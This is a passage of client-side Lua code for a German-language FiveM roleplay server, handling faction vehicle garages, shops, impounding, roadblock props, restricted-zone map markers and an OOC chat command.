                                    nickname = v.name,
                                    stored = v.stored,
                                    model = props.model,
                                    plate = props.plate,
                                    hash = props.model,
                                    grade = v.grade,
                                    job = PlayerData.job.name
                                })
                            end
                            headlights[props.plate] = v.headlights
                            allVehicleProps[props.plate] = props
                        end
                    end

                    if #garage > 0 then
                        ESX.UI.Menu.CloseAll()
                        SetNuiFocus(true, true)
                        SendNUIMessage({
                            action = "showGarage",
                            isBoss = (PlayerData.grade_name == "boss"),
                            state = true,
                            vehicles = garage,
                            job = PlayerData.job.name,
                            type = "heli",
                            resourcename = GetCurrentResourceName()
                        })
                    else
                        ESX.ShowNotification(_U('garage_empty'))
                    end
                else
                    ESX.ShowNotification(_U('garage_empty'))
                end
            end, type)
        elseif data.current.action == 'store_garage' then
            StoreNearbyVehicle(playerCoords)
        end
    end, function(data, menu)
        menu.close()
    end)
end

function OpenVehicleSpawnerMenu(type, station, part, partNum)
    local playerCoords = GetEntityCoords(PlayerPedId())
    local VehicleType = Config.Gangs[station].VehicleType
    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle', {
        title    = _U('garage_title'),
        align    = 'top-left',
        elements = {
            {label = _U('garage_storeditem'), action = 'garage'},
            {label = _U('garage_storeitem'), action = 'store_garage'},
            {label = _U('garage_buyitem'), action = 'buy_vehicle'}
    }}, function(data, menu)
        if data.current.action == 'buy_vehicle' then
            local shopElements = {}
            local shopCoords = Config.Gangs[station].Vehicles[partNum].InsideShop
        
            local authorizedVehicles
            local shouldOpenUi = false
            if VehicleType == "mafia" or VehicleType == "gang"  or VehicleType == "biker" then
                authorizedVehicles = Config.BuyableVehicles[VehicleType][PlayerData.job.grade_name]
                shouldOpenUi = true
            else
                authorizedVehicles = Config.Gangs[station].Vehicles[partNum].AuthorizedVehicles[type][PlayerData.job.grade_name]
                shouldOpenUi = false
            end

            if authorizedVehicles then
                if #authorizedVehicles > 0 then
                    if shouldOpenUi then
                        for k,vehicle in ipairs(authorizedVehicles) do
                            if IsModelInCdimage(vehicle.model) then
                                local vehicleLabel = GetLabelText(GetDisplayNameFromVehicleModel(vehicle.model))

                                table.insert(shopElements, {
                                    label = ('%s - <span style="color:green;">%s</span>'):format(vehicleLabel, _U('shop_item', ESX.Math.GroupDigits(Config.Autopreis))),
                                    name  = vehicleLabel,
                                    model = vehicle.model,
                                    price = vehicle.price,
                                    props = vehicle.props,
                                    type  = type
                                })
                            end
                        end
                    else
                        for k,vehicle in ipairs(authorizedVehicles) do
                            if IsModelInCdimage(vehicle.model) then
                                local vehicleLabel = GetLabelText(GetDisplayNameFromVehicleModel(vehicle.model))
                            
                                table.insert(shopElements, {
                                    label = ('%s - <span style="color:green;">%s</span>'):format(vehicleLabel, _U('shop_item', ESX.Math.GroupDigits(Config.Autopreis))),
                                    name  = vehicleLabel,
                                    model = vehicle.model,
                                    price = Config.Autopreis,
                                    props = props,
                                    type  = type
                                })
                            end
                        end
                    end

                    if #shopElements > 0 then
                        OpenShopMenu(shopElements, playerCoords, shopCoords, shouldOpenUi)
                    else
                        ESX.ShowNotification(_U('garage_notauthorized'))
                    end
                else
                    ESX.ShowNotification(_U('garage_notauthorized'))
                end
            else
                ESX.ShowNotification(_U('garage_notauthorized'))
            end
        elseif data.current.action == 'garage' then

            if VehicleType == "fib" or VehicleType == "cia" or VehicleType == "police" or VehicleType == "taxi" or VehicleType == "army" or VehicleType == "mechanic" or VehicleType == "lspa" then
                local garage = {}
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:retrieveStaatsJobVehicles', function(jobVehicles)
                    if #jobVehicles > 0 then
                        local allVehicleProps = {}
                        local headlights = {}
                        for k,v in ipairs(jobVehicles) do
                            local props = json.decode(v.vehicle)

                            if IsModelInCdimage(props.model) then
                                local vehicleName = GetLabelText(GetDisplayNameFromVehicleModel(props.model))
                                local label = ('%s'):format(vehicleName)
                                if v.stored then
                                    table.insert(garage, {
                                        label = label,
                                        nickname = v.name,
                                        stored = v.stored,
                                        model = string.lower(GetDisplayNameFromVehicleModel(props.model)),
                                        hash = props.model,
                                        plate = props.plate,
                                        grade = v.grade,
                                        job = PlayerData.job.name
                                    })
                                end
                                headlights[props.plate] = v.headlights
                                allVehicleProps[props.plate] = props
                            end
                        end

                        if #garage > 0 then
                            ESX.UI.Menu.CloseAll()
                            SetNuiFocus(true, true)
                            SendNUIMessage({
                                action = "showGarage",     
                                isBoss = (PlayerData.job.grade_name == "boss"),
                                state = true,
                                vehicles = garage,
                                type = "car",
                                resourcename = GetCurrentResourceName()
                            })
                        else
                            ESX.ShowNotification(_U('garage_empty'))
                        end
                    else
                        ESX.ShowNotification(_U('garage_empty'))
                    end
                end, type)
            elseif VehicleType == "gang" or VehicleType == "mafia" or VehicleType == "biker" then 
                local jobgarage = {}
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupichund:retrieveBadfrakVehicles', function(jobVehicles)
                    if #jobVehicles > 0 then
                        local allVehicleProps = {}
                        local headlights = {}
                        for k,v in ipairs(jobVehicles) do
                            local props = json.decode(v.vehicle)

                            if IsModelInCdimage(props.model) then
                                local vehicleName = GetLabelText(GetDisplayNameFromVehicleModel(props.model))
                                local label = ('%s'):format(vehicleName)
                                if v.stored then
                                    table.insert(jobgarage, {
                                        label = label,
                                        nickname = v.name,
                                        stored = v.stored,
                                        model = string.lower(GetDisplayNameFromVehicleModel(props.model)),
                                        plate = props.plate,	
                                        hash = props.model,
                                        grade = v.grade,
                                        job = PlayerData.job.name
                                    })
                                end
                                headlights[props.plate] = v.headlights
                                allVehicleProps[props.plate] = props
                            end
                        end

                        if #jobgarage > 0 then
                            ESX.UI.Menu.CloseAll()
                            SetNuiFocus(true, true)
                            SendNUIMessage({
                                action = "showGarage",     
                                isBoss = (PlayerData.job.grade_name == "boss"),
                                state = true,
                                vehicles = jobgarage,
                                type = "car",
                                resourcename = GetCurrentResourceName()
                            })
                        else
                            ESX.ShowNotification(_U('garage_empty'))
                        end
                    else
                        ESX.ShowNotification(_U('garage_empty'))
                    end
                end, type)
            end
        elseif data.current.action == 'store_garage' then
            StoreNearbyVehicle(playerCoords)
        end
    end, function(data, menu)
        menu.close()
    end)
end

function StoreNearbyVehicle(playerCoords)
    local vehicles, vehiclePlates = ESX.Game.GetVehiclesInArea(playerCoords, 10.0), {}

    if #vehicles > 0 then
        for k,v in ipairs(vehicles) do

            -- Make sure the vehicle we're saving is empty, or else it wont be deleted
            if GetVehicleNumberOfPassengers(v) == 0 and IsVehicleSeatFree(v, -1) then
                table.insert(vehiclePlates, {
                    vehicle = v,
                    plate = ESX.Math.Trim(GetVehicleNumberPlateText(v)),
                    headlights = GetVehicleXenonLightsColor(v)
                })
            end
        end
    else
        ESX.ShowNotification(_U('garage_store_nearby'))
        return
    end

    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:storeNearbyVehicle', function(storeSuccess, foundNum)
        if storeSuccess then
            local vehicleId = vehiclePlates[foundNum]
            local attempts = 0
            ESX.Game.DeleteVehicle(vehicleId.vehicle)
            IsBusy = true

            Citizen.CreateThread(function()
                BeginTextCommandBusyspinnerOn('STRING')
                AddTextComponentString(_U('garage_storing'))
                EndTextCommandBusyspinnerOn(4)

                while IsBusy do
                    Citizen.Wait(100)
                end

                BusyspinnerOff()
            end)

            -- Workaround for vehicle not deleting when other players are near it.
            while DoesEntityExist(vehicleId.vehicle) do
                Citizen.Wait(500)
                attempts = attempts + 1

                -- Give up
                if attempts > 30 then
                    break
                end

                vehicles = ESX.Game.GetVehiclesInArea(playerCoords, 30.0)
                if #vehicles > 0 then
                    for k,v in ipairs(vehicles) do
                        if ESX.Math.Trim(GetVehicleNumberPlateText(v)) == vehicleId.plate then
                            ESX.Game.DeleteVehicle(v)
                            break
                        end
                    end
                end
            end

            IsBusy = false
            ESX.ShowNotification(_U('garage_has_stored'))
        else
            ESX.ShowNotification(_U('garage_has_notstored'))
        end
    end, vehiclePlates)
end

AddEventHandler('awanta_gangscriptweilwireskönnendupic:hasExitedEntityZone', function(entity)
    if CurrentAction == 'remove_entity' then
        CurrentAction = nil
        CurrentActionMsg = nil
    end
end)


AddEventHandler('awanta_gangscriptweilwireskönnendupic:hasEnteredEntityZone', function(entity)
    local playerPed = PlayerPedId()

    if PlayerData.job and PlayerData.job.name == 'police' or PlayerData.job.name == 'cia' or PlayerData.job.name == 'unicorn' or PlayerData.job.name == 'army' or PlayerData.job.name == 'fib' and IsPedOnFoot(playerPed) then
        CurrentAction     = 'remove_entity'
        CurrentActionMsg  = 'Drücke ~INPUT_PICKUP~ um das Objekt zu entfernen'
        CurrentActionData = {entity = entity}
    end

    if GetEntityModel(entity) == GetHashKey('p_ld_stinger_s') then
        local playerPed = PlayerPedId()
        local coords    = GetEntityCoords(playerPed)

        if IsPedInAnyVehicle(playerPed, false) then
            local vehicle = GetVehiclePedIsIn(playerPed)

            for i=0, 7, 1 do
                SetVehicleTyreBurst(vehicle, i, true, 1000)
            end
        end
    end
end)
function OpenGWD(player)
    local elements = {}
    table.insert(elements, {label = "GWD Note Setzten", value = 'set'})
    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_interaction', {
        title    = _U('vehicle_interaction'),
        align    = 'top-left',
        elements = elements
    }, function(data2, menu2)
        if data2.current.value == "set" then
            ESX.UI.Menu.Open('dialog', GetCurrentResourceName(), 'customrechnung2',{ 
                title = "GWD Note"
            }, function(data2, menu2)

                local note = tonumber(data2.value)
                if type(note) == "number" then
                    if note == nil then
                        ESX.ShowNotification("Du musst eine Note angeben")
                    else
                        menu2.close()
                        local closestPlayer, closestDistance = ESX.Game.GetClosestPlayer()
                        if closestPlayer == -1 or closestDistance > 4.0 then
                            ESX.ShowNotification("Es ist niemand in der Nähe!")
                        else
                            TriggerServerEvent('awanta_gangscript:setGWD', player, note)
                        end
                    end
                else
                    ESX.ShowNotification("Du musst eine Note angeben")
                end

            end, function(data2, menu2)
                menu2.close()
            end)
        end
    end, function(data2, menu2)
        menu2.close()
    end)
end
function openspawnobject()
    local elements = {}
    table.insert(elements, {label = _U('cone'), model = 'prop_roadcone02a'})
    table.insert(elements, {label = _U('barrier'), model = 'prop_barrier_work05'})
    --table.insert(elements, {label = _U('spikestrips'), model = 'p_ld_stinger_s'})
    table.insert(elements, {label = 'Box', model = 'prop_boxpile_07d'})
    table.insert(elements, {label = 'Stein Barriere', model = 'prop_mp_barrier_01'})

    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_interaction', {
        title    = _U('vehicle_interaction'),
        align    = 'top-left',
        elements = elements
    }, function(data2, menu2)
        local playerPed = PlayerPedId()
        local coords, forward = GetEntityCoords(playerPed), GetEntityForwardVector(playerPed)
        local objectCoords = (coords + forward * 1.0)
        ESX.Game.SpawnObject(data2.current.model, objectCoords, function(obj)
            SetEntityHeading(obj, GetEntityHeading(playerPed))
            PlaceObjectOnGroundProperly(obj)
        end)
    end, function(data2, menu2)
        menu2.close()
    end)
end

Citizen.CreateThread(function()
    local trackedEntities = {
        'prop_roadcone02a',
        'prop_barrier_work05',
        'p_ld_stinger_s',
        'prop_boxpile_07d',
        'prop_mp_barrier_01'
    }

    while true do
        Citizen.Wait(500)

        if PlayerData.job.name == 'police' or PlayerData.job.name == 'lssd' or PlayerData.job.name == 'army' or PlayerData.job.name == 'fib' or PlayerData.job.name == 'cia' then
            local playerPed = PlayerPedId()
            local playerCoords = GetEntityCoords(playerPed)
    
            local closestDistance = -1
            local closestEntity   = nil
    
            for i=1, #trackedEntities, 1 do
                local object = GetClosestObjectOfType(playerCoords, 3.0, GetHashKey(trackedEntities[i]), false, false, false)
    
                if DoesEntityExist(object) then
                    local objCoords = GetEntityCoords(object)
                    local distance = #(playerCoords - objCoords)
    
                    if closestDistance == -1 or closestDistance > distance then
                        closestDistance = distance
                        closestEntity   = object
                    end
                end
            end
            if closestDistance ~= -1 and closestDistance <= 3.0 then
                if LastEntity ~= closestEntity then
                    TriggerEvent('awanta_gangscriptweilwireskönnendupic:hasEnteredEntityZone', closestEntity)
                    LastEntity = closestEntity
                end
            else
                if LastEntity then
                    TriggerEvent('awanta_gangscriptweilwireskönnendupic:hasExitedEntityZone', LastEntity)
                    LastEntity = nil
                end
            end
        end
    end
end)

function openVehicleInteraction()
    local elements  = {}
    local playerPed = PlayerPedId()
    local vehicle = ESX.Game.GetVehicleInDirection()

    if DoesEntityExist(vehicle) then
        table.insert(elements, {label = _U('vehicle_info'), value = 'vehicle_infos'})
        table.insert(elements, {label = _U('pick_lock'), value = 'hijack_vehicle'})
        table.insert(elements, {label = _U('impound'), value = 'impound'})
    else
        table.insert(elements, {label = _U('search_database'), value = 'search_database'})
    end



    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_interaction', {
        title    = _U('vehicle_interaction'),
        align    = 'top-left',
        elements = elements
    }, function(data2, menu2)
        local coords  = GetEntityCoords(playerPed)
        vehicle = ESX.Game.GetVehicleInDirection()
        action  = data2.current.value

        if action == 'search_database' then
            LookupVehicle()
        elseif DoesEntityExist(vehicle) then
            if action == 'vehicle_infos' then
                local vehicleData = ESX.Game.GetVehicleProperties(vehicle)
                OpenVehicleInfosMenu(vehicleData)
            elseif action == 'hijack_vehicle' then
                if IsAnyVehicleNearPoint(coords.x, coords.y, coords.z, 3.0) then
                    TaskStartScenarioInPlace(playerPed, 'WORLD_HUMAN_WELDING', 0, true)
                    Citizen.Wait(20000)
                    ClearPedTasksImmediately(playerPed)

                    SetVehicleDoorsLocked(vehicle, 1)
                    SetVehicleDoorsLockedForAllPlayers(vehicle, false)
                    ESX.ShowNotification(_U('vehicle_unlocked'))
                end
            elseif action == 'impound' then
             
                if isImpounding then
                    return
                end
                -- is the script busy?

                isImpounding = true
                ESX.ShowHelpNotification(_U('impound_prompt'))
                TaskStartScenarioInPlace(playerPed, 'CODE_HUMAN_MEDIC_TEND_TO_DEAD', 0, true)

                -- keep track of that vehicle!
                Citizen.CreateThread(function()
                    while isImpounding do
                        Citizen.Wait(1000)
                        
                        vehicle = GetClosestVehicle(coords.x, coords.y, coords.z, 3.0, 0, 71)
                        if not DoesEntityExist(vehicle) and isImpounding then
                            ESX.ShowNotification(_U('impound_canceled_moved'))
                            ESX.ClearTimeout(currentTask.task)
                            ClearPedTasks(playerPed)
                            isImpounding = false
                            break
                        end
                    end
                end)
                Citizen.Wait(10000)
                ClearPedTasks(playerPed)
                ImpoundVehicle(vehicle)
            end
        else
            ESX.ShowNotification(_U('no_vehicles_nearby'))
        end

    end, function(data2, menu2)
        menu2.close()
    end)
end

function GetAvailableVehicleSpawnPoint(station, part, partNum)
    local spawnPoints = Config.Gangs[station].Vehicles[partNum].SpawnPoints
    local found, foundSpawnPoint = false, nil

    for i=1, #spawnPoints, 1 do
        if ESX.Game.IsSpawnPointClear(spawnPoints[i].coords, spawnPoints[i].radius) then
            found, foundSpawnPoint = true, spawnPoints[i]
            break
        end
    end

    if found then
        return true, foundSpawnPoint
    else
        ESX.ShowNotification(_U('vehicle_blocked'))
        return false
    end
end

function GetAvailableVehicleSpawnPointHeli(station, part, partNum)
    local spawnPoints = Config.Gangs[station].Helicopters[partNum].SpawnPoints
    local found, foundSpawnPoint = false, nil

    for i=1, #spawnPoints, 1 do
        if ESX.Game.IsSpawnPointClear(spawnPoints[i].coords, spawnPoints[i].radius) then
            found, foundSpawnPoint = true, spawnPoints[i]
            break
        end
    end

    if found then
        return true, foundSpawnPoint
    else
        ESX.ShowNotification(_U('vehicle_blocked'))
        return false
    end
end

function OpenShopMenu(elements, restoreCoords, shopCoords, shouldOpenUI)
    savedCoords = restoreCoords
    if not shouldOpenUI then
        local playerPed = PlayerPedId()

        isInShopMenu = true
        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_shop', {
            title    = _U('vehicleshop_title'),
            align    = 'top-left',
            elements = elements
        }, function(data, menu)
            ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_shop_confirm', {
                title    = _U('vehicleshop_confirm', data.current.name, data.current.price),
                align    = 'top-left',
                elements = {
                    {label = _U('confirm_no'), value = 'no'},
                    {label = _U('confirm_yes'), value = 'yes'}
            }}, function(data2, menu2)
                if data2.current.value == 'yes' then
                    local newPlate = exports['awanta_vehicleshop']:GeneratePlate()
                    local vehicle  = GetVehiclePedIsIn(playerPed, false)
                    local props    = ESX.Game.GetVehicleProperties(vehicle)
                    props.plate    = newPlate
    
                    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:buyJobVehicle', function (bought)
                        if bought then
                            ESX.ShowNotification(_U('vehicleshop_bought', data.current.name, ESX.Math.GroupDigits(data.current.price)))
    
                            isInShopMenu = false
                            ESX.UI.Menu.CloseAll()
                            DeleteSpawnedVehicles()
                            FreezeEntityPosition(playerPed, false)
                            SetEntityVisible(playerPed, true)
    
                            ESX.Game.Teleport(playerPed, restoreCoords)
                        else
                            ESX.ShowNotification(_U('vehicleshop_money'))
                            menu2.close()
                        end
                    end, props, data.current.type)
                else
                    menu2.close()
                end
            end, function(data2, menu2)
                menu2.close()
            end)
        end, function(data, menu)
            isInShopMenu = false
            ESX.UI.Menu.CloseAll()
    
            DeleteSpawnedVehicles()
            FreezeEntityPosition(playerPed, false)
            SetEntityVisible(playerPed, true)
    
            ESX.Game.Teleport(playerPed, restoreCoords)
        end, function(data, menu)
            DeleteSpawnedVehicles()
            WaitForVehicleToLoad(data.current.model)
    
            ESX.Game.SpawnLocalVehicle(data.current.model, shopCoords, 0.0, function(vehicle)
                table.insert(spawnedVehicles, vehicle)
                TaskWarpPedIntoVehicle(playerPed, vehicle, -1)
                FreezeEntityPosition(vehicle, true)
                SetModelAsNoLongerNeeded(data.current.model)
    
                if data.current.props then
                    ESX.Game.SetVehicleProperties(vehicle, data.current.props)
                end
            end)
        end)
    
        WaitForVehicleToLoad(elements[1].model)
        ESX.Game.SpawnLocalVehicle(elements[1].model, shopCoords, 0.0, function(vehicle)
            table.insert(spawnedVehicles, vehicle)
            TaskWarpPedIntoVehicle(playerPed, vehicle, -1)
            FreezeEntityPosition(vehicle, true)
            SetModelAsNoLongerNeeded(elements[1].model)
    
            if elements[1].props then
                ESX.Game.SetVehicleProperties(vehicle, elements[1].props)
            end
        end)
    else
        local cars = {}
        isInShopMenu = true
        for i = 1, #elements, 1 do
            table.insert(cars, {
                name  = elements[i].name,
                model = elements[i].model,
                price = elements[i].price,
                props = elements[i].props,
                type  = elements[i].type
            })
        end
        ESX.UI.Menu.CloseAll()
        SendNUIMessage({
            action = "show",
            state = true,
            resourcename = GetCurrentResourceName()
        })
        SendNUIMessage({
            action = "setData",
            cars = cars
             
        })
        SetNuiFocus(true, true)
    end
end

function OpenVehicleInfosMenu(vehicleData)
    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getVehicleInfos', function(retrivedInfo)
        local elements = {{label = _U('plate', retrivedInfo.plate)}}

        if not retrivedInfo.owner then
            table.insert(elements, {label = _U('owner_unknown')})
        else
            table.insert(elements, {label = _U('owner', retrivedInfo.owner)})
        end

        ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_infos', {
            title    = _U('vehicle_info'),
            align    = 'top-left',
            elements = elements
        }, nil, function(data, menu)
            menu.close()
        end)
    end, vehicleData.plate)
end
function LookupVehicle()
    ESX.UI.Menu.Open('dialog', GetCurrentResourceName(), 'lookup_vehicle', {
        title = _U('search_database_title'),
    }, function(data, menu)
        local length = string.len(data.value)
        if not data.value or length < 2 or length > 8 then
            ESX.ShowNotification(_U('search_database_error_invalid'))
        else
            ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getVehicleInfos', function(retrivedInfo)
                local elements = {{label = _U('plate', retrivedInfo.plate)}}
                menu.close()

                if not retrivedInfo.owner then
                    table.insert(elements, {label = _U('owner_unknown')})
                else
                    table.insert(elements, {label = _U('owner', retrivedInfo.owner)})
                end

                ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'vehicle_infos', {
                    title    = _U('vehicle_info'),
                    align    = 'top-left',
                    elements = elements
                }, nil, function(data2, menu2)
                    menu2.close()
                end)
            end, data.value)

        end
    end, function(data, menu)
        menu.close()
    end)
end

function DeleteSpawnedVehicles()
    while #spawnedVehicles > 0 do
        local vehicle = spawnedVehicles[1]
        ESX.Game.DeleteVehicle(vehicle)
        table.remove(spawnedVehicles, 1)
    end
end

function WaitForVehicleToLoad(modelHash)
    modelHash = (type(modelHash) == 'number' and modelHash or GetHashKey(modelHash))

    if not HasModelLoaded(modelHash) then
        RequestModel(modelHash)

        BeginTextCommandBusyspinnerOn('STRING')
        AddTextComponentString(_U('vehicleshop_awaiting_model'))
        EndTextCommandBusyspinnerOn(4)

        while not HasModelLoaded(modelHash) do
            Citizen.Wait(0)
            DisableAllControlActions(0)
        end

        BusyspinnerOff()
    end
end
function ImpoundVehicle(vehicle)
    --local vehicleName = GetLabelText(GetDisplayNameFromVehicleModel(GetEntityModel(vehicle)))
    ESX.Game.DeleteVehicle(vehicle)
    ESX.ShowNotification(_U('impound_successful'))
    isImpounding = false
end



RegisterNetEvent('awanta_sperrzone:setBlips')
AddEventHandler('awanta_sperrzone:setBlips', function(officerName, officerServerId, officerPlayer, blipVector, streetName)
    RemoveBlip(blipX)
    RemoveBlip(blipY)
    blipX = AddBlipForCoord(blipVector.x, blipVector.y, blipVector.z)
    blipY = AddBlipForRadius(blipVector.x, blipVector.y, blipVector.z, 150.0)
    SetBlipSprite(blipX, 161)
    SetBlipAsShortRange(blipX, true)
    SetBlipColour(blipX, Config.color)
    SetBlipScale(blipX, Config.blipXradius)
    PulseBlip(blipX)
    BeginTextCommandSetBlipName('STRING')
    AddTextComponentString(Config.blipTitle)
    EndTextCommandSetBlipName(blipX)
    SetBlipAlpha(blipY, 80)
    SetBlipColour(blipY, Config.color)
end)

RegisterNetEvent('awanta_sperrzone:removeBlips')
AddEventHandler('awanta_sperrzone:removeBlips', function(officerName, officerServerId, officerPlayer, blipVector, streetName)
    RemoveBlip(blipX)
    RemoveBlip(blipY)
end)

RegisterCommand("pd", function()
    if PlayerData.job.name == 'police' or PlayerData.job.name == 'lssd' or PlayerData.job.name == 'army' or PlayerData.job.name == 'fib' or PlayerData.job.name == 'cia' then
        if PlayerData.job.grade_name == 'rang8' or PlayerData.job.grade_name == 'rang9' or PlayerData.job.grade_name == 'rang11' or PlayerData.job.grade_name == 'boss' then
            TriggerEvent("awanta_sperrzone:SperrzoneMenu")
        else
            TriggerEvent(Config.notifications, Config.notificationsColor, Config.notificationsTitle, "Du kannst keine Sperrzonen ausrufen!", 5000, "police")
        end
    end
end)

RegisterNetEvent('awanta_sperrzone:SperrzoneMenu')
AddEventHandler('awanta_sperrzone:SperrzoneMenu', function(source)
        SperrzoneMenu()
end)

function SperrzoneMenu()
    ESX.UI.Menu.Open(
        'default', GetCurrentResourceName(), 'menu',
        {
            title    = Config.MenuTitle,
            align    = 'top-left',
            elements = {
                { label = Config.Menu1, value = "sperrzone_erstellen" },
                { label = Config.Menu2, value = "sperrzone_delete" }
            }
        }, 

    function(data, menu)

        local action = data.current.value
        PlayerData = ESX.GetPlayerData()

        if action == "sperrzone_erstellen" then
        sperrzone = true
        local blipVector = vector3(GetEntityCoords(GetPlayerPed(PlayerId()), true))
        local officerName = GetPlayerName(PlayerId())
        officerServerId = GetPlayerServerId(PlayerId())
        officerPlayer = GetPlayerFromServerId(officerServerId)
        local x, y, z = table.unpack(GetEntityCoords(GetPlayerPed(-1)))
        local streetName, crossing = GetStreetNameAtCoord(x, y, z)
        streetName = GetStreetNameFromHashKey(streetName)
        TriggerServerEvent('awanta_sperrzone:setBlips', officerName, officerServerId, officerPlayer, blipVector, streetName)
        --TriggerEvent(Config.notifications, Config.notificationsColor, Config.notificationsTitle, "Du hast eine Sperrzone ausgerufen!")
        TriggerEvent('furkan_notify', "#7e0000", "REGIERUNG", "Du hast eine Sperrzone ausgerufen!", 5000, "police")

        elseif action == "sperrzone_delete" then
        sperrzone = false
        local blipVector = vector3(GetEntityCoords(GetPlayerPed(PlayerId()), true))
        local officerName = GetPlayerName(PlayerId())
        officerServerId = GetPlayerServerId(PlayerId())
        officerPlayer = GetPlayerFromServerId(officerServerId)
        local x, y, z = table.unpack(GetEntityCoords(GetPlayerPed(-1)))
        local streetName, crossing = GetStreetNameAtCoord(x, y, z)
        streetName = GetStreetNameFromHashKey(streetName)
        TriggerServerEvent('awanta_sperrzone:removeBlips', officerName, officerServerId, officerPlayer, blipVector, streetName)
        --TriggerEvent(Config.notifications, Config.notificationsColor, Config.notificationsTitle, "Du hast eine Sperrzone gelöscht!", 5000, "police")
        TriggerEvent('furkan_notify', "#7e0000", "REGIERUNG", "Du hast eine Sperrzone gelöscht!", 5000, "police")
        end
    end, function(data, menu)
        menu.close()
    end)	
end

RegisterNetEvent("sperrzonenotify")
AddEventHandler("sperrzonenotify", function(streetName)
    local x, y, z = table.unpack(GetEntityCoords(GetPlayerPed(-1)))
    local streetName, crossing = GetStreetNameAtCoord(x, y, z)
    streetName = GetStreetNameFromHashKey(streetName)
    TriggerEvent('furkan_notify', '#7e0000', 'REGIERUNG', 'Die Regierung ruft eine Sperrzone bei ' ..streetName.. ' aus!', 5000, "police")
end)

RegisterNetEvent("sperrzonenotify2")
AddEventHandler("sperrzonenotify2", function(streetName)
    local x, y, z = table.unpack(GetEntityCoords(GetPlayerPed(-1)))
    local streetName, crossing = GetStreetNameAtCoord(x, y, z)
    streetName = GetStreetNameFromHashKey(streetName)
    TriggerEvent('furkan_notify', '#7e0000', 'REGIERUNG', 'Die Regierung ruft eine Sperrzone bei ' ..streetName.. ' zurück!', 5000, "police")
end)

--OOC Command
RegisterCommand('ooc', function(source, args)
local closestPlayer, closestDistance = ESX.Game.GetClosestPlayer()
local argString = table.concat(args, " ")

if closestPlayer ~= -1 and closestDistance <= 8.0 then
TriggerServerEvent('awanta:oocdiesdasbruda', GetPlayerServerId(PlayerId()), GetPlayerServerId(closestPlayer), argString)
else
TriggerEvent("furkan_notify", "#7e0000", "OOC", "Keine Spieler in der Nähe")
end
end)
AddEventHandler('esx:onPlayerDeath', function(data)
    local weapon = data.deathCause
    if weapon == 2024373456 then
        TriggerEvent('furkan_notify', '#7e0000', 'INFORMATION', 'Du wurdest von Gummigeschossen getroffen, du bist nun 30 Sekunden bewusstlos', 30000, 'police')
        Wait(30000)
        TriggerEvent('awanta_ambulancejob:revive')
        TriggerEvent('furkan_notify', '#7e0000', 'INFORMATION', 'Du bist nun wieder bei Bewusstsein', 5000, 'police')
        
    end
end)

RegisterNUICallback('updateName', function(data,cb )
    local plate = data.plate
    local name = data.name
    local ctype = data.type

    if (ctype == "name") then
        TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:changeName', plate, name)
        SetNuiFocus(false, false)
        SendNUIMessage({
           action = "showGarage",
           isBoss = false,
           state = false
       })
    elseif (ctype == "grade") then
        TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:updateGrade', plate, tonumber(name))
        SetNuiFocus(false, false)
        SendNUIMessage({
           action = "showGarage",
           isBoss = false,
           state = false
       })
    end

end)
RegisterNUICallback('escape', function()
    isInShopMenu = false
    SetNuiFocus(false, false)
    SendNUIMessage({
        action = "show",
        isBoss = false,
        state = false
    })
end)	
RegisterNUICallback('preview', function(data, cb)
    DeleteSpawnedVehicles()
    WaitForVehicleToLoad(data.car)
    local playerPed = GetPlayerPed(-1)
    ESX.Game.SpawnLocalVehicle(data.car, vector3(228.5, -993.5, -99.5), 0.0, function(vehicle)
        table.insert(spawnedVehicles, vehicle)
        TaskWarpPedIntoVehicle(playerPed, vehicle, -1)
        FreezeEntityPosition(vehicle, true)
        SetModelAsNoLongerNeeded(data.car)
    end)
    SetNuiFocus(false, false)
    SendNUIMessage({
        action = "show",
        isBoss = false,
        state = false
    })
end)

RegisterNUICallback('tow', function(data, cb)
    
    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getVehicleGarageInfos', function(info, canparkout)
        if canparkout then
            local foundSpawn, spawnPoint = true, Config.TowPlace[currentTow].spawn.Pos

            if foundSpawn then
                print(data.hash)
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:canImpoundSpawn',function(can)
                    if can then
                        local vehicleProps = json.decode(info.vehicle)
                        ESX.Game.SpawnVehicle(tonumber(data.hash), Config.TowPlace[currentTow].spawn.Pos, Config.TowPlace[currentTow].spawn.Heading, function(vehicle)
                        
                            ESX.Game.SetVehicleProperties(vehicle, vehicleProps)
                            exports['awanta_tankstelle']:SetFuel(callback_vehicle, vehicleProps.fuelLevel)
                            SetVehicleNumberPlateText(vehicle, info.plate)
            
                            TriggerServerEvent('awanta_autoladen:setJobVehicleStateGang', info.plate, 2)
            
                            TaskWarpPedIntoVehicle(PlayerPedId(), vehicle, -1)
                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fahrzeug erfolgreich ausgeparkt!", 5000, "frak", PlayerData.job.name)
                            ToggleVehicleMod(vehicle, 22, true) -- toggle xenon
                            SetVehicleXenonLightsColor(vehicle, info.headlights)
                            SetNuiFocus(false, false)
                            SendNUIMessage({
                                action = "showTow",
                                state = false
                            })
                        end)
                    else
                        SetNuiFocus(false, false)
                        SendNUIMessage({
                            action = "showTow",
                            state = false
                        })
                    end
                end)
            end
        else
            SetNuiFocus(false, false)
            SendNUIMessage({
                action = "showTow",
                state = false
            })
            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Dein Rang ist zu niedrig um dieses Fahrzeug auszuparken!", 5000, "frak", PlayerData.job.name)
        end
    end, data.plate)
end)


RegisterNUICallback('parkOut', function(data, cb)
    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getVehicleGarageInfos', function(info, canparkout)

